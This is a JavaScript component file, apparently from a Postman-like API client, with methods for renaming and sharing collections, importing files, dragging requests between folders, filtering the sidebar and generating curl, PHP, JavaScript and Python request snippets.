        .map(p => `${encodeURIComponent(p.key)}=${encodeURIComponent(p.value)}`)
        .join('&');

    if (params) {
        this.currentRequest.url = `${baseUrl}?${params}`;
    } else {
        this.currentRequest.url = baseUrl;
    }
},

// Renaming
startRenamingCollection(collection) {
    collection.isRenaming = true;
    collection.newName = collection.name;
    this.$nextTick(() => {
        const el = document.getElementById(`rename-collection-${collection.id}`);
        if (el) el.focus();
    });
},

saveRenamedCollection(collection) {
    if (!collection.newName || collection.newName === collection.name) {
        collection.isRenaming = false;
        return;
    }

    axios.put(`/api/workspaces/${this.workspaceId}/collections/${collection.id}`, { name: collection.newName })
        .then(res => {
            collection.name = collection.newName;
            collection.isRenaming = false;
            toastr.success('Collection renamed');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error renaming collection');
        });
},

startRenamingRequest(req) {
    req.isRenaming = true;
    req.newName = req.name;
    this.$nextTick(() => {
        const el = document.getElementById(`rename-request-${req.id}`);
        if (el) el.focus();
    });
},

saveRenamedRequest(req) {
    if (!req.newName || req.newName === req.name) {
        req.isRenaming = false;
        return;
    }

    axios.put(`/api/collections/${req.collection_id}/requests/${req.id}`, { name: req.newName })
        .then(res => {
            req.name = req.newName;
            req.isRenaming = false;
            if (this.currentRequest && this.currentRequest.id === req.id) {
                this.currentRequest.name = req.newName;
            }
            toastr.success('Request renamed');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error renaming request');
        });
},

// Tooltip / Variable Resolution
resolveVariable(content) {
    if (!content || !content.includes('{' + '{')) return content;
    let resolved = content;
    const env = this.environments.find(e => e.id == this.currentEnvironmentId);
    if (env && env.variables) {
        env.variables.forEach(v => {
            resolved = resolved.replace(new RegExp('\\{\\{' + v.key + '\\}\\}', 'g'), v.value);
        });
    }
    return resolved;
},

// ... existing modal methods ...
openCollectionModal() {
    this.targetCollectionId = null;
    this.newCollectionName = '';
    this.showCollectionModal = true;
},

submitCollection() {
    if (!this.newCollectionName) return;
    axios.post(`/api/workspaces/${this.workspaceId}/collections`, {
        name: this.newCollectionName,
        parent_id: this.targetCollectionId // Use targetCollectionId for sub-collections
    })
        .then(() => {
            this.fetchCollections();
            this.showCollectionModal = false;
            this.targetCollectionId = null;
            toastr.success('Collection created');
        });
},

openSubCollectionModal(collection) {
    this.targetCollectionId = collection.id;
    this.newCollectionName = '';
    this.showCollectionModal = true;
},

openRequestModal(collection) {
    this.targetCollectionId = collection.id;
    this.newRequestName = '';
    this.newRequestMethod = 'GET';
    this.showRequestModal = true;
},

openImportModal() {
    this.importFile = null;
    this.showImportModal = true;
},

importCollection() {
    if (!this.importFile) return;
    this.importing = true;

    const formData = new FormData();
    formData.append('file', this.importFile);

    axios.post(`/api/workspaces/${this.workspaceId}/import-collection`, formData, {
        headers: { 'Content-Type': 'multipart/form-data' }
    })
        .then(res => {
            toastr.success('Collection imported successfully');
            this.fetchCollections();
            this.showImportModal = false;
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Import failed');
        })
        .finally(() => {
            this.importing = false;
        });
},

submitRequest() {
    if (!this.newRequestName) return;
    axios.post(`/api/collections/${this.targetCollectionId}/requests`, {
        name: this.newRequestName,
        method: this.newRequestMethod
    }).then(() => {
        this.fetchCollections();
        this.showRequestModal = false;
        toastr.success('Request created');
    });
},

toggleCollection(collection) {
    collection.expanded = !collection.expanded;
},

handleRequestDragStart(event, request) {
    event.dataTransfer.setData('requestId', request.id);
    event.dataTransfer.setData('sourceCollectionId', request.collection_id);
    event.dataTransfer.effectAllowed = 'move';
},

handleRequestDrop(event, targetCollection) {
    const requestId = event.dataTransfer.getData('requestId');
    const sourceCollectionId = event.dataTransfer.getData('sourceCollectionId');

    if (!requestId || targetCollection.id == sourceCollectionId) return;

    axios.put(`/api/collections/${sourceCollectionId}/requests/${requestId}`, {
        collection_id: targetCollection.id
    })
        .then(() => {
            this.fetchCollections();
            toastr.success('Request moved');
        })
        .catch(err => {
            toastr.error('Error moving request');
        });
},

openShareModal(collection) {
    this.sharingCollection = collection;
    this.shareEmail = '';
    this.sharePermission = 'view';
    this.showShareModal = true;
    this.fetchCollectionPermissions();
},

fetchCollectionPermissions() {
    if (!this.sharingCollection) return;
    axios.get(`/api/collections/${this.sharingCollection.id}/permissions`)
        .then(res => {
            this.collectionPermissions = res.data;
        });
},

addCollectionPermission() {
    if (!this.shareEmail) return;
    axios.post(`/api/collections/${this.sharingCollection.id}/permissions`, {
        email: this.shareEmail,
        permission: this.sharePermission
    })
        .then(res => {
            this.collectionPermissions.push(res.data);
            this.shareEmail = '';
            toastr.success('Permission added');
        })
        .catch(err => {
            toastr.error(err.response?.data?.message || 'Error adding permission');
        });
},

removeCollectionPermission(perm) {
    if (!confirm('Remove this user\'s access?')) return;
    axios.delete(`/api/collections/${this.sharingCollection.id}/permissions/${perm.id}`)
        .then(() => {
            this.collectionPermissions = this.collectionPermissions.filter(p => p.id !== perm.id);
            toastr.success('Permission removed');
        });
},

methodColor(method) {
    const colors = {
        'GET': 'text-green-400',
        'POST': 'text-yellow-400',
        'PUT': 'text-blue-400',
        'DELETE': 'text-red-400',
        'PATCH': 'text-purple-400'
    };
    return colors[method] || 'text-gray-400';
},

generateCodeSnippet() {
    if (!this.currentRequest) return '';

    switch (this.selectedCodeLanguage) {
        case 'curl':
            return this.generateCurlSnippet();
        case 'php':
            return this.generatePhpSnippet();
        case 'javascript':
            return this.generateJavaScriptSnippet();
        case 'python':
            return this.generatePythonSnippet();
        default:
            return this.generateCurlSnippet();
    }
},

generateCurlSnippet() {
    const method = this.currentRequest.method;
    let url = this.resolveString(this.currentRequest.url);

    // Add query params to URL
    const params = this.keyValueListToObj(this.currentRequest.params_list);
    const queryString = new URLSearchParams();
    Object.entries(params).forEach(([key, value]) => {
        queryString.append(this.resolveString(key), this.resolveString(value));
    });
    if (queryString.toString()) {
        url += (url.includes('?') ? '&' : '?') + queryString.toString();
    }

    let curlCommand = `curl --location '${url}'`;

    // Add method if not GET
    if (method !== 'GET') {
        curlCommand += ` \\\n  --request ${method}`;
    }

    // Add headers
    const headers = this.keyValueListToObj(this.currentRequest.headers_list);
    Object.entries(headers).forEach(([key, value]) => {
        const resolvedKey = this.resolveString(key);
        const resolvedValue = this.resolveString(value);
        curlCommand += ` \\\n  --header '${resolvedKey}: ${resolvedValue}'`;
    });

    // Add body
    if (method !== 'GET' && method !== 'HEAD') {
        if (this.currentRequest.body_type === 'json' && this.currentRequest.body) {
            const resolvedBody = this.resolveString(this.currentRequest.body);
            curlCommand += ` \\\n  --data '${resolvedBody.replace(/'/g, "'\\''")}'`;
        } else if (this.currentRequest.body_type === 'form-data') {
            this.currentRequest.body_form_data_list.forEach(field => {
                if (field.enabled && field.key) {
                    const key = this.resolveString(field.key);
                    const value = this.resolveString(field.value);
                    if (field.type === 'file') {
                        curlCommand += ` \\\n  --form '${key}=@/path/to/file'`;
                    } else {
                        curlCommand += ` \\\n  --form '${key}=${value}'`;
                    }
                }
            });
        }
    }

    return curlCommand;
},

generatePhpSnippet() {
    const method = this.currentRequest.method;
    let url = this.resolveString(this.currentRequest.url);

    const params = this.keyValueListToObj(this.currentRequest.params_list);
    const queryString = new URLSearchParams();
    Object.entries(params).forEach(([key, value]) => {
        queryString.append(this.resolveString(key), this.resolveString(value));
    });
    if (queryString.toString()) {
        url += (url.includes('?') ? '&' : '?') + queryString.toString();
    }

    let phpCode = '<' + '?php\\n\\n$curl = curl_init();\\n\\ncurl_setopt_array($curl, [\\n  CURLOPT_URL => \'' + url + '\',\\n  CURLOPT_RETURNTRANSFER => true,\\n  CURLOPT_ENCODING => \'\',\\n  CURLOPT_MAXREDIRS => 10,\\n  CURLOPT_TIMEOUT => 0,\\n  CURLOPT_FOLLOWLOCATION => true,\\n  CURLOPT_HTTP_VERSION => CURL_HTTP_VERSION_1_1,\\n  CURLOPT_CUSTOMREQUEST => \'' + method + '\',';

    const headers = this.keyValueListToObj(this.currentRequest.headers_list);
    const headerArray = Object.entries(headers).map(([key, value]) => {
        return `'${this.resolveString(key)}: ${this.resolveString(value)}'`;
    });

    if (headerArray.length > 0) {
        phpCode += `\n  CURLOPT_HTTPHEADER => [\n    ${headerArray.join(',\n    ')}\n  ],`;
    }

    if (method !== 'GET' && method !== 'HEAD' && this.currentRequest.body_type === 'json' && this.currentRequest.body) {
        const resolvedBody = this.resolveString(this.currentRequest.body);
        phpCode += `\n  CURLOPT_POSTFIELDS => '${resolvedBody.replace(/'/g, "\\'")}',`;
    }

    phpCode += `\n]);\n\n$response = curl_exec($curl);\n\ncurl_close($curl);\necho $response;`;

    return phpCode;
},

generateJavaScriptSnippet() {
    const method = this.currentRequest.method;
    let url = this.resolveString(this.currentRequest.url);

    const params = this.keyValueListToObj(this.currentRequest.params_list);
    const queryString = new URLSearchParams();
    Object.entries(params).forEach(([key, value]) => {
        queryString.append(this.resolveString(key), this.resolveString(value));
    });
    if (queryString.toString()) {
        url += (url.includes('?') ? '&' : '?') + queryString.toString();
    }

    const headers = this.keyValueListToObj(this.currentRequest.headers_list);
    const headersObj = {};
    Object.entries(headers).forEach(([key, value]) => {
        headersObj[this.resolveString(key)] = this.resolveString(value);
    });

    let jsCode = `fetch('${url}', {\n  method: '${method}',\n  headers: ${JSON.stringify(headersObj, null, 2)}`;

    if (method !== 'GET' && method !== 'HEAD' && this.currentRequest.body_type === 'json' && this.currentRequest.body) {
        const resolvedBody = this.resolveString(this.currentRequest.body);
        jsCode += `,\n  body: JSON.stringify(${resolvedBody})`;
    }

    jsCode += `\n})\n.then(response => response.json())\n.then(data => console.log(data))\n.catch(error => console.error('Error:', error));`;

    return jsCode;
},

generatePythonSnippet() {
    const method = this.currentRequest.method.toLowerCase();
    let url = this.resolveString(this.currentRequest.url);

    const params = this.keyValueListToObj(this.currentRequest.params_list);
    const queryString = new URLSearchParams();
    Object.entries(params).forEach(([key, value]) => {
        queryString.append(this.resolveString(key), this.resolveString(value));
    });
    if (queryString.toString()) {
        url += (url.includes('?') ? '&' : '?') + queryString.toString();
    }

    let pythonCode = `import requests\n\nurl = "${url}"\n\n`;

    const headers = this.keyValueListToObj(this.currentRequest.headers_list);
    if (Object.keys(headers).length > 0) {
        pythonCode += `headers = {\n`;
        Object.entries(headers).forEach(([key, value], index, array) => {
            const comma = index < array.length - 1 ? ',' : '';
            pythonCode += `  "${this.resolveString(key)}": "${this.resolveString(value)}"${comma}\n`;
        });
        pythonCode += `}\n\n`;
    }

    if (method !== 'get' && method !== 'head' && this.currentRequest.body_type === 'json' && this.currentRequest.body) {
        const resolvedBody = this.resolveString(this.currentRequest.body);
        pythonCode += `payload = ${resolvedBody}\n\n`;
    }

    pythonCode += `response = requests.${method}(url`;
    if (Object.keys(headers).length > 0) {
        pythonCode += `, headers=headers`;
    }
    if (method !== 'get' && method !== 'head' && this.currentRequest.body_type === 'json' && this.currentRequest.body) {
        pythonCode += `, json=payload`;
    }
    pythonCode += `)\n\nprint(response.text)`;

    return pythonCode;
},

copyCodeSnippet() {
    const code = this.generateCodeSnippet();
    navigator.clipboard.writeText(code).then(() => {
        toastr.success('Code copied to clipboard!');
    }).catch(err => {
        toastr.error('Failed to copy code');
    });
},

statusColor(status) {
    if (!status) return 'text-gray-400 bg-gray-500/10';
    if (status >= 200 && status < 300) return 'text-green-500 bg-green-500/10';
    if (status >= 300 && status < 400) return 'text-yellow-500 bg-yellow-500/10';
    if (status >= 400 && status < 500) return 'text-red-500 bg-red-500/10';
    return 'text-red-500 bg-red-500/10';
},

statusText(status) {
    return status === 200 ? 'OK' : '';
},
// Sidebar Resizing
startResizing(e) {
    this.isResizingSidebar = true;
    document.body.style.cursor = 'ew-resize';
    document.body.style.userSelect = 'none';

    const moveHandler = (event) => {
        if (!this.isResizingSidebar) return;
        this.sidebarWidth = Math.max(150, Math.min(600, event.clientX - 48)); // 48 is activity bar width
    };

    const upHandler = () => {
        this.isResizingSidebar = false;
        document.body.style.cursor = '';
        document.body.style.userSelect = '';
        window.removeEventListener('mousemove', moveHandler);
        window.removeEventListener('mouseup', upHandler);
    };

    window.addEventListener('mousemove', moveHandler);
    window.addEventListener('mouseup', upHandler);
},

                // Search Filter
                get filteredMockServers() {
    if (!this.mockServerSearchQuery) {
        return this.mockServers;
    }
    const query = this.mockServerSearchQuery.toLowerCase();
    return this.mockServers.filter(server =>
        server.name.toLowerCase().includes(query) ||
        (server.description && server.description.toLowerCase().includes(query))
    );
},

                get filteredCollections() {
    if (!this.searchQuery) return this.collections;

    const query = this.searchQuery.toLowerCase();

    const filterItem = (item) => {
        const nameMatch = item.name.toLowerCase().includes(query);

        // Check children (folders)
        const matchingChildren = (item.all_children || []).map(filterItem).filter(Boolean);

        // Check requests
        const matchingRequests = (item.requests || []).filter(req => req.name.toLowerCase().includes(query));

        if (nameMatch || matchingChildren.length > 0 || matchingRequests.length > 0) {
            return {
                ...item,
                expanded: true, // Expand if matches found
                all_children: matchingChildren,
                requests: nameMatch ? item.requests : matchingRequests // If folder matches, show all requests? Or just matching? Let's show matching requests only unless folder matches. Actually user usually wants to see contents if folder matches. Let's keep it simple: if folder matches, show all.
            };
        }
        return null;
    };

    return this.collections.map(filterItem).filter(Boolean);
},

            }
        }
